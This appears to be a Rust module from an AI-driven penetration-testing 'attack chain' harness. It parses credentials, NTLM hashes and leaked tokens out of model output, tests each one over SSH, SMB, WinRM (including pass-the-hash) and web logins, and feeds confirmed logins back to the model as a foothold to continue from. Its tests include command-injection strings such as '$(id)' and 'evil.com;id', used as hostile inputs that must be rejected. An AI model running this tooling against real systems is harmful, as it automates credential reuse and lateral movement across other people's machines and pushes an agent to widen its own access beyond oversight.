//! Deterministic credential testing between chain rounds.
//!
//! The attack-chain loop already carries "loot" (credentials, tokens, hosts) from
//! one round to the next as free text, and asks the NEXT model call to decide
//! what to do with it. That means whether a found credential actually gets tried
//! anywhere depends on the model choosing to, in prose, inside a single reply —
//! and if it doesn't, the loop moves on having "found" a credential it never used.
//!
//! This module closes that gap deterministically: it parses the loot for
//! credential-shaped entries, tries each one against the service it names (or
//! every known service of the right kind when it doesn't), and returns a
//! structured, VERIFIED/FAILED result per attempt. That result is handed to the
//! next round as a fact ("this credential WORKS on this host over SSH, you are
//! authenticated") instead of a lead the model might act on — so the chain
//! continues from a confirmed foothold, not a hope.
//!
//! Every probe is a single authenticated connection attempt (`sshpass -p ...
//! ssh ... exit`, `netexec smb ... -u ... -p ...`), never a brute-force spray:
//! this tests credentials THIS run already produced, against hosts already in
//! scope, not a wordlist.

use serde::{Deserialize, Serialize};
use std::collections::BTreeSet;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Credential {
    pub user: String,
    pub secret: String,
    /// Empty when the loot line did not name a host — tried against every
    /// known host of a matching service instead.
    pub host: String,
    /// `password` or `hash` (NTLM/NTHash reuse via pass-the-hash).
    pub kind: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProbeResult {
    pub credential: Credential,
    pub service: String, // ssh | smb | winrm | http-basic | http-form
    pub host: String,
    pub verified: bool,
    /// What the harness actually ran, for the audit trail.
    pub command: String,
    /// Clipped output/evidence.
    pub evidence: String,
}

/// Parse `user:secret@host` / `user:secret` / `cred:user:pass@host` loot lines.
/// Silently skips anything that doesn't match; loot is free text and most of it
/// is not a credential.
pub fn parse_loot(loot: &[String], drops: &crate::drop_log::DropLog) -> Vec<Credential> {
    let mut out = Vec::new();
    let mut seen = BTreeSet::new();
    for raw in loot {
        let l = raw.trim();
        let lo = l.to_ascii_lowercase();
        // A bare secret with no username — an API key or bearer token lifted
        // from a sourcemap, a leaked `.env`, a response header. Tested against
        // the target's own API (service "bearer"), never against a password
        // field.
        let token_prefix = ["token:", "apikey:", "api_key:", "bearer:"].iter().find(|p| lo.starts_with(**p)).map(|p| p.len());
        if let Some(plen) = token_prefix {
            let rest = &l[plen..];
            let (val, host) = match rest.rsplit_once('@') {
                Some((v, h)) if host_intent(h) => {
                    if !credential_host_ok(h) {
                        drops.record(crate::drop_log::DropReason::UnsafeHost);
                        continue;
                    }
                    (v.trim().to_string(), h.to_string())
                }
                _ => (rest.trim().to_string(), String::new()),
            };
            if val.len() >= 8
                && val.len() <= 2048
                && crate::host_url_value_policy::safe_token(&val)
                && !val.contains('<')
                && !val.contains('>')
                && !val.contains(' ')
            {
                let key = format!("token:{val}@{host}");
                if seen.insert(key) {
                    out.push(Credential { user: String::new(), secret: val, host, kind: "token".into() });
                }
            } else {
                drops.record(crate::drop_log::DropReason::UnsafeValue);
            }
            continue;
        }
        // Other loot shapes the chain loop also produces — never credentials.
        if ["host:", "endpoint:", "url:", "access:", "secret-file:", "key:", "note:"].iter().any(|p| lo.starts_with(p)) {
            continue;
        }
        let l = l.strip_prefix("cred:").or_else(|| l.strip_prefix("credential:")).unwrap_or(l);
        let is_hash = l.to_ascii_lowercase().contains("hash") || l.to_ascii_lowercase().contains("ntlm");
        // Split on the LAST '@' only, and only when what follows it is
        // host-intent — a password containing '@' must not be mistaken for a
        // user@host separator.
        let (body, host) = match l.rsplit_once('@') {
            Some((b, h)) if host_intent(h) => {
                if !credential_host_ok(h) {
                    drops.record(crate::drop_log::DropReason::UnsafeHost);
                    continue;
                }
                (b, h.to_string())
            }
            _ => (l, String::new()),
        };
        let Some((user, secret)) = body.split_once(':') else { continue };
        let user = user.trim().trim_start_matches("user=").to_string();
        let secret = secret.trim().to_string();
        if user.is_empty() || secret.is_empty() || user.len() > 128 || secret.len() > 256 {
            drops.record(crate::drop_log::DropReason::UnsafeValue);
            continue;
        }
        // Reject anything that still looks like a template/placeholder.
        if secret.contains('<') || secret.contains('>') {
            drops.record(crate::drop_log::DropReason::UnsafeValue);
            continue;
        }
        let key = format!("{user}:{secret}@{host}");
        if seen.insert(key) {
            out.push(Credential { user, secret, host, kind: if is_hash { "hash".into() } else { "password".into() } });
        }
    }
    out
}

fn host_intent(h: &str) -> bool {
    h.contains('.')
        || h.contains(':')
        || (h.len() >= 2 && h.starts_with('[') && h.ends_with(']'))
}

fn credential_host_ok(h: &str) -> bool {
    !h.contains('[') && !h.contains(']') && crate::host_url_value_policy::safe_host(h)
}

/// Hosts a web probe or recon mentioned, by scanning `recon` and `endpoints` for
/// bare IPs/hosts. Used when a credential's loot line didn't name one.
pub fn known_hosts(recon: &str, endpoints: &[String]) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let ip_re = regex::Regex::new(r"\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b").unwrap();
    for cap in ip_re.captures_iter(recon) {
        let h = cap[1].to_string();
        if !out.contains(&h) {
            out.push(h);
        }
    }
    for e in endpoints {
        let h = e.trim_start_matches("host:");
        if host_intent(h) && credential_host_ok(h) && !out.contains(&h.to_string()) {
            out.push(h.to_string());
        }
    }
    out.truncate(20);
    out
}

const FORM_PATHS: &[&str] = &["/login", "/api/login", "/signin", "/Account/Login", "/auth/login", "/user/login"];
const BEARER_PATHS: &[&str] = &["/api/me", "/api/user", "/api/v1/me", "/api/account", "/api/whoami", "/"];

fn valid_host(host: &str, drops: &crate::drop_log::DropLog) -> Option<String> {
    if !crate::host_url_value_policy::safe_host(host) {
        crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeHost);
        return None;
    }
    Some(crate::host_url_value_policy::host_arg(host))
}

fn authority(host: &str, drops: &crate::drop_log::DropLog) -> Option<String> {
    if !crate::host_url_value_policy::safe_host(host) {
        crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeHost);
        return None;
    }
    match crate::host_url_value_policy::url_authority(host, None) {
        Ok(a) => Some(a),
        Err(_) => {
            crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeHost);
            None
        }
    }
}

fn valid_value(v: &str, drops: &crate::drop_log::DropLog) -> bool {
    if crate::host_url_value_policy::safe_arg_value(v) {
        true
    } else {
        crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeValue);
        false
    }
}

/// Build the probe command(s) for one (credential, host, service). `timeout_secs`
/// bounds a single connection attempt. Each entry is `(program, argv)`.
pub(crate) fn probe_command(
    c: &Credential,
    host: &str,
    service: &str,
    timeout_secs: u64,
    drops: &crate::drop_log::DropLog,
) -> Option<Vec<(String, Vec<String>)>> {
    let t = timeout_secs.to_string();
    match service {
        "ssh" if c.kind == "password" => {
            if !valid_value(&c.user, drops) || !valid_value(&c.secret, drops) {
                return None;
            }
            let h = valid_host(host, drops)?;
            Some(vec![(
                "sshpass".into(),
                vec![
                    "-p".into(),
                    c.secret.clone(),
                    "ssh".into(),
                    "-o".into(),
                    "StrictHostKeyChecking=no".into(),
                    "-o".into(),
                    format!("ConnectTimeout={timeout_secs}"),
                    "-o".into(),
                    "BatchMode=no".into(),
                    format!("{}@{}", c.user, h),
                    "echo NS_AUTH_OK; id; hostname".into(),
                ],
            )])
        }
        "smb" => {
            if !valid_value(&c.user, drops) || !valid_value(&c.secret, drops) {
                return None;
            }
            let h = valid_host(host, drops)?;
            let flag = if c.kind == "hash" { "-H" } else { "-p" };
            Some(vec![(
                "netexec".into(),
                vec![
                    "smb".into(),
                    h,
                    "-u".into(),
                    c.user.clone(),
                    flag.into(),
                    c.secret.clone(),
                    "--timeout".into(),
                    t,
                ],
            )])
        }
        "winrm" => {
            if !valid_value(&c.user, drops) || !valid_value(&c.secret, drops) {
                return None;
            }
            let h = valid_host(host, drops)?;
            Some(vec![(
                "netexec".into(),
                vec![
                    "winrm".into(),
                    h,
                    "-u".into(),
                    c.user.clone(),
                    "-p".into(),
                    c.secret.clone(),
                    "--timeout".into(),
                    t,
                ],
            )])
        }
        "http-basic" if c.kind == "password" => {
            if !valid_value(&c.user, drops) || !valid_value(&c.secret, drops) {
                return None;
            }
            let auth = authority(host, drops)?;
            Some(vec![(
                "curl".into(),
                vec![
                    "-s".into(),
                    "-o".into(),
                    "/dev/null".into(),
                    "-w".into(),
                    "%{http_code}".into(),
                    "-m".into(),
                    t,
                    "-u".into(),
                    format!("{}:{}", c.user, c.secret),
                    format!("https://{auth}/"),
                ],
            )])
        }
        "http-form" if c.kind == "password" => {
            if !valid_value(&c.user, drops) || !valid_value(&c.secret, drops) {
                return None;
            }
            let auth = authority(host, drops)?;
            let mut cmds = Vec::new();
            for path in FORM_PATHS {
                let url = format!("https://{auth}{path}");
                if !crate::host_url_value_policy::safe_url(&url) {
                    crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeUrl);
                    return None;
                }
                cmds.push((
                    "curl".into(),
                    vec![
                        "-s".into(),
                        "-i".into(),
                        "-m".into(),
                        t.clone(),
                        "-X".into(),
                        "POST".into(),
                        url,
                        "--data-urlencode".into(),
                        format!("username={}", c.user),
                        "--data-urlencode".into(),
                        format!("password={}", c.secret),
                        "--data-urlencode".into(),
                        format!("email={}", c.user),
                        "-w".into(),
                        "\nHTTPCODE:%{http_code} EFFURL:%{url_effective}".into(),
                    ],
                ));
            }
            Some(cmds)
        }
        "bearer" if c.kind == "token"
            && crate::host_url_value_policy::safe_token(&c.secret)
            && crate::host_url_value_policy::safe_arg_value(&c.secret) =>
        {
            let auth = authority(host, drops)?;
            let mut cmds = Vec::new();
            for path in BEARER_PATHS {
                let url = format!("https://{auth}{path}");
                if !crate::host_url_value_policy::safe_url(&url) {
                    crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeUrl);
                    return None;
                }
                let mut bearer = vec![
                    "-s".into(),
                    "-o".into(),
                    "/dev/null".into(),
                    "-w".into(),
                    "BEARER=%{http_code}".into(),
                    "-m".into(),
                    t.clone(),
                    "-H".into(),
                    format!("Authorization: Bearer {}", c.secret),
                    url.clone(),
                ];
                // Keep argv order close to the old curl invocation: headers before URL.
                let url_arg = bearer.pop().unwrap();
                bearer.push(url_arg);
                cmds.push(("curl".into(), bearer));
                let apikey = vec![
                    "-s".into(),
                    "-o".into(),
                    "/dev/null".into(),
                    "-w".into(),
                    "APIKEY=%{http_code}".into(),
                    "-m".into(),
                    t.clone(),
                    "-H".into(),
                    format!("X-Api-Key: {}", c.secret),
                    url,
                ];
                cmds.push(("curl".into(), apikey));
            }
            Some(cmds)
        }
        "bearer" if c.kind == "token" => {
            crate::host_url_value_policy::reject(drops, crate::drop_log::DropReason::UnsafeValue);
            None
        }
        _ => None,
    }
}

fn parse_form_response(path: &str, out: &str) -> String {
    let code = out
        .rsplit_once("HTTPCODE:")
        .and_then(|(_, r)| r.split_whitespace().next())
        .unwrap_or("000");
    let eff = out
        .rsplit_once("EFFURL:")
        .and_then(|(_, r)| r.split_whitespace().next())
        .unwrap_or("");
    let (headers, body) = match out.find("\r\n\r\n") {
        Some(i) => (&out[..i], &out[i + 4..]),
        None => match out.find("\n\n") {
            Some(i) => (&out[..i], &out[i + 2..]),
            None => (out, ""),
        },
    };
    let cookie = headers
        .lines()
        .filter(|l| l.trim_start().to_ascii_lowercase().starts_with("set-cookie:"))
        .count();
    let lo_body = body.to_ascii_lowercase();
    let errtext = usize::from(["invalid", "incorrect", "denied", "failed", "error"]
        .iter()
        .any(|w| lo_body.contains(w)));
    format!("PATH={path} CODE={code} EFF={eff} COOKIE={cookie} ERR={errtext}")
}

fn success_from_output(service: &str, out: &str) -> bool {
    let lo = out.to_ascii_lowercase();
    match service {
        "ssh" => lo.contains("ns_auth_ok"),
        "smb" | "winrm" => lo.contains("[+]") && !lo.contains("[-]"),
        "http-basic" => out.trim() == "200" || out.trim() == "204",
        "http-form" => out.lines().any(|l| {
            let cookie = field(l, "COOKIE=").and_then(|v| v.parse::<u32>().ok()).unwrap_or(0);
            let err = field(l, "ERR=").and_then(|v| v.parse::<u32>().ok()).unwrap_or(1);
            let code = field(l, "CODE=").unwrap_or_default();
            cookie > 0 && err == 0 && matches!(code.as_str(), "200" | "302" | "303")
        }),
        "bearer" => out.lines().any(|l| field(l, "BEARER=").as_deref() == Some("200") || field(l, "APIKEY=").as_deref() == Some("200")),
        _ => false,
    }
}

/// Pull `KEY=value` out of one space-separated report line.
fn field(line: &str, key: &str) -> Option<String> {
    line.split_whitespace().find_map(|tok| tok.strip_prefix(key)).map(|v| v.to_string())
}

/// Run one probe via `runner` (an argv executor). `runner` returns `None` when
/// the tool is missing or the command failed to even start — NOT when the
/// credential was rejected (that is a normal `Some(output)` with a failure
/// marker in it).
pub async fn probe<F, Fut>(
    c: &Credential,
    host: &str,
    service: &str,
    timeout_secs: u64,
    drops: &crate::drop_log::DropLog,
    runner: F,
) -> Option<ProbeResult>
where
    F: Fn((String, Vec<String>)) -> Fut,
    Fut: std::future::Future<Output = Option<String>>,
{
    let cmds = probe_command(c, host, service, timeout_secs, drops)?;
    let display = cmds
        .iter()
        .map(|(p, args)| format!("{} {}", p, args.join(" ")))
        .collect::<Vec<_>>()
        .join(" ; ");
    let mut combined = String::new();
    for (i, cmd) in cmds.into_iter().enumerate() {
        let out = runner(cmd).await?;
        match service {
            "http-form" => {
                let path = FORM_PATHS.get(i).copied().unwrap_or("/");
                combined.push_str(&parse_form_response(path, &out));
                combined.push('\n');
            }
            _ => {
                combined.push_str(&out);
                if !combined.ends_with('\n') {
                    combined.push('\n');
                }
            }
        }
    }
    let verified = success_from_output(service, &combined);
    Some(ProbeResult {
        credential: c.clone(),
        service: service.to_string(),
        host: host.to_string(),
        verified,
        command: display,
        evidence: combined.chars().take(600).collect(),
    })
}

/// Services worth trying for a credential: the one its loot line named, or
/// every candidate service when it named none.
pub fn services_for(c: &Credential) -> Vec<&'static str> {
    match c.kind.as_str() {
        "hash" => vec!["smb", "winrm"],
        "token" => vec!["bearer"],
        _ => vec!["ssh", "smb", "winrm", "http-basic", "http-form"],
    }
}

/// Loot lines to carry into the NEXT round: a confirmed access fact for every
/// verified probe, so the next model call starts from "you are authenticated"
/// rather than "here is a credential, maybe try it".
pub fn verified_loot(results: &[ProbeResult]) -> Vec<String> {
    results
        .iter()
        .filter(|r| r.verified)
        .map(|r| if r.credential.kind == "token" {
            format!("access:{} via {} — VERIFIED, the leaked token/API-key {} is live, authenticate with it and continue from this foothold",
                r.host, r.service, r.credential.secret)
        } else {
            format!("access:{}@{} via {} — VERIFIED, authenticate with user={} secret={} and continue from this foothold",
                r.credential.user, r.host, r.service, r.credential.user, r.credential.secret)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_credential_shaped_loot_and_skips_everything_else() {
        let loot = vec![
            "cred:admin:S3cr3t!@10.0.0.5".to_string(),
            "svc_sql:P@ssw0rd123".to_string(),
            "token:eyJabc".to_string(),
            "host:10.0.0.9".to_string(),
            "user=bob:<password>".to_string(),
        ];
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        let creds = parse_loot(&loot, &drops);
        assert_eq!(creds.len(), 2);
        assert_eq!(creds[0], Credential { user: "admin".into(), secret: "S3cr3t!".into(), host: "10.0.0.5".into(), kind: "password".into() });
        assert_eq!(creds[1].user, "svc_sql");
        assert!(creds[1].host.is_empty());
    }

    #[test]
    fn duplicate_loot_lines_are_deduped() {
        let loot = vec!["cred:a:b@h".to_string(), "cred:a:b@h".to_string()];
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        assert_eq!(parse_loot(&loot, &drops).len(), 1);
    }

    #[test]
    fn a_hash_is_classified_for_pass_the_hash_services_only() {
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        let creds = parse_loot(&vec!["cred:admin:aad3b435b51404eeaad3b435b51404ee_hash@10.0.0.5".to_string()], &drops);
        assert_eq!(creds[0].kind, "hash");
        assert_eq!(services_for(&creds[0]), vec!["smb", "winrm"]);
    }

    #[test]
    fn hosts_are_found_in_recon_text() {
        let hosts = known_hosts("scan found 10.0.0.5 and 10.0.0.9 (dc01)", &[]);
        assert_eq!(hosts, vec!["10.0.0.5", "10.0.0.9"]);
    }

    #[tokio::test]
    async fn a_successful_ssh_probe_is_verified_and_a_rejected_one_is_not() {
        let c = Credential { user: "root".into(), secret: "hunter2".into(), host: "10.0.0.5".into(), kind: "password".into() };
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        let ok = probe(&c, "10.0.0.5", "ssh", 5, &drops, |_cmd| async { Some("NS_AUTH_OK\nuid=0(root)\nhost01".to_string()) }).await.unwrap();
        assert!(ok.verified);
        let bad = probe(&c, "10.0.0.5", "ssh", 5, &drops, |_cmd| async { Some("Permission denied (publickey,password)".to_string()) }).await.unwrap();
        assert!(!bad.verified);
    }

    #[tokio::test]
    async fn a_missing_tool_yields_no_result_not_a_false_negative() {
        let c = Credential { user: "a".into(), secret: "b".into(), host: "h".into(), kind: "password".into() };
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        assert!(probe(&c, "h", "ssh", 5, &drops, |_| async { None }).await.is_none());
    }

    #[test]
    fn verified_loot_carries_the_secret_forward_as_a_confirmed_foothold() {
        let r = ProbeResult { credential: Credential { user: "admin".into(), secret: "S3cr3t!".into(), host: "".into(), kind: "password".into() },
                               service: "ssh".into(), host: "10.0.0.5".into(), verified: true, command: String::new(), evidence: String::new() };
        let unverified = ProbeResult { verified: false, ..r.clone() };
        let loot = verified_loot(&[r, unverified]);
        assert_eq!(loot.len(), 1);
        assert!(loot[0].contains("VERIFIED") && loot[0].contains("secret=S3cr3t!"));
    }

    #[tokio::test]
    async fn parse_loot_rejects_hostile_and_bracketed_hosts_without_folding_or_spawning() {
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::sync::Arc;

        let rejected = [
            "user:pass@evil.com;id",
            "token:abcdefgh@$(id).com",
            "user:pass@[fd00::1]",
        ];
        for row in rejected {
            let (tx, mut rx) = tokio::sync::mpsc::channel(8);
            let drops = crate::drop_log::DropLog::new(tx);
            let creds = parse_loot(&[row.to_string()], &drops);
            assert!(creds.is_empty(), "{row} must not yield a probe credential");
            assert_eq!(drops.count(), 1, "one drop for {row}");
            drops.flush().await;
            let expected = "dropped: unsafe host";
            assert_eq!(rx.recv().await.as_deref(), Some(expected));
            assert!(rx.try_recv().is_err(), "exactly one line for {row}");

            let spawns = Arc::new(AtomicUsize::new(0));
            for c in &creds {
                for svc in services_for(c) {
                    let s = spawns.clone();
                    let _ = probe(c, "10.0.0.5", svc, 5, &drops, move |_cmd| {
                        let s = s.clone();
                        async move {
                            s.fetch_add(1, Ordering::SeqCst);
                            Some(String::new())
                        }
                    }).await;
                }
            }
            assert_eq!(spawns.load(Ordering::SeqCst), 0, "zero runner calls for {row}");
        }

        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        let drops = crate::drop_log::DropLog::new(tx);
        let folded = parse_loot(&["user:pa@ss".to_string()], &drops);
        assert_eq!(folded.len(), 1);
        assert_eq!(folded[0].user, "user");
        assert_eq!(folded[0].secret, "pa@ss");
        assert_eq!(folded[0].host, "");

        let accepted = parse_loot(&["user:pass@10.0.0.5".to_string()], &drops);
        assert_eq!(accepted.len(), 1);
        assert_eq!(accepted[0].user, "user");
        assert_eq!(accepted[0].secret, "pass");
        assert_eq!(accepted[0].host, "10.0.0.5");
        assert_eq!(accepted[0].kind, "password");
    }
}

#[cfg(test)]
mod sec004a_probe_tests {
    use super::*;

    fn drops() -> crate::drop_log::DropLog {
        let (tx, _rx) = tokio::sync::mpsc::channel(8);
        crate::drop_log::DropLog::new(tx)
    }

    #[test]
    fn credtest_probe_argv_keeps_credentials_as_single_elements() {
        let d = drops();
        let hostile_secret = "p a s s;$(id)`x`";
        let hostile_user = "us er;$(id)";

        let ssh = Credential { user: hostile_user.into(), secret: hostile_secret.into(), host: "a.example".into(), kind: "password".into() };
        let cmds = probe_command(&ssh, "a.example", "ssh", 5, &d).unwrap();
        assert_eq!(cmds.len(), 1);
        assert_eq!(cmds[0].0, "sshpass");
        assert_eq!(cmds[0].1, vec![
            "-p".to_string(), hostile_secret.to_string(), "ssh".to_string(),
            "-o".to_string(), "StrictHostKeyChecking=no".to_string(),
            "-o".to_string(), "ConnectTimeout=5".to_string(),
            "-o".to_string(), "BatchMode=no".to_string(),
            format!("{hostile_user}@a.example"),
            "echo NS_AUTH_OK; id; hostname".to_string(),
        ]);
        assert_eq!(cmds[0].1.iter().filter(|a| *a == hostile_secret).count(), 1);
        assert!(!cmds[0].1.last().unwrap().contains(hostile_secret));

        let user = "adm in;$(id)";
        let secret = "pw;$(id)";
        for (kind, flag) in [("password", "-p"), ("hash", "-H")] {
            let c = Credential { user: user.into(), secret: secret.into(), host: "dc.example".into(), kind: kind.into() };
            let cmds = probe_command(&c, "dc.example", "smb", 7, &d).unwrap();
            assert_eq!(cmds[0].0, "netexec");
            assert_eq!(cmds[0].1, vec![
                "smb".to_string(), "dc.example".to_string(), "-u".to_string(), user.to_string(),
                flag.to_string(), secret.to_string(), "--timeout".to_string(), "7".to_string(),
            ]);
        }

        let c = Credential { user: user.into(), secret: secret.into(), host: "win.example".into(), kind: "password".into() };
        let cmds = probe_command(&c, "win.example", "winrm", 9, &d).unwrap();
        assert_eq!(cmds[0].0, "netexec");
        assert_eq!(cmds[0].1, vec![
            "winrm".to_string(), "win.example".to_string(), "-u".to_string(), user.to_string(),
            "-p".to_string(), secret.to_string(), "--timeout".to_string(), "9".to_string(),
        ]);

        let basic = Credential { user: user.into(), secret: secret.into(), host: "10.0.0.5".into(), kind: "password".into() };
        let cmds = probe_command(&basic, "10.0.0.5", "http-basic", 4, &d).unwrap();
        assert_eq!(cmds[0].0, "curl");
        assert_eq!(cmds[0].1.last().unwrap(), "https://10.0.0.5/");
        let cred_arg = format!("{user}:{secret}");
        assert_eq!(cmds[0].1.iter().filter(|a| **a == cred_arg).count(), 1);

        let form = probe_command(&basic, "10.0.0.5", "http-form", 4, &d).unwrap();
        assert_eq!(form.len(), FORM_PATHS.len());
        for (cmd, path) in form.iter().zip(FORM_PATHS.iter()) {
            assert_eq!(cmd.0, "curl");
            assert_eq!(cmd.1.iter().filter(|a| **a == format!("username={user}")).count(), 1);
            assert_eq!(cmd.1.iter().filter(|a| **a == format!("password={secret}")).count(), 1);
            assert_eq!(cmd.1.iter().filter(|a| **a == format!("email={user}")).count(), 1);
            assert!(cmd.1.contains(&format!("https://10.0.0.5{path}")));
        }

        let token = "tok.-_+/=;$(id)`x`";
        let bearer = Credential { user: String::new(), secret: token.into(), host: "api.example".into(), kind: "token".into() };
        let cmds = probe_command(&bearer, "api.example", "bearer", 3, &d).unwrap();
        assert_eq!(cmds.len(), BEARER_PATHS.len() * 2);
        assert_eq!(cmds[0].1.iter().filter(|a| **a == format!("Authorization: Bearer {token}")).count(), 1);
        assert_eq!(cmds[1].1.iter().filter(|a| **a == format!("X-Api-Key: {token}")).count(), 1);
        for cmd in &cmds {
            assert_eq!(cmd.0, "curl");
            assert!(!crate::exec_boundary::is_shell_basename(&cmd.0));
        }
        assert_eq!(d.count(), 0);
    }
}
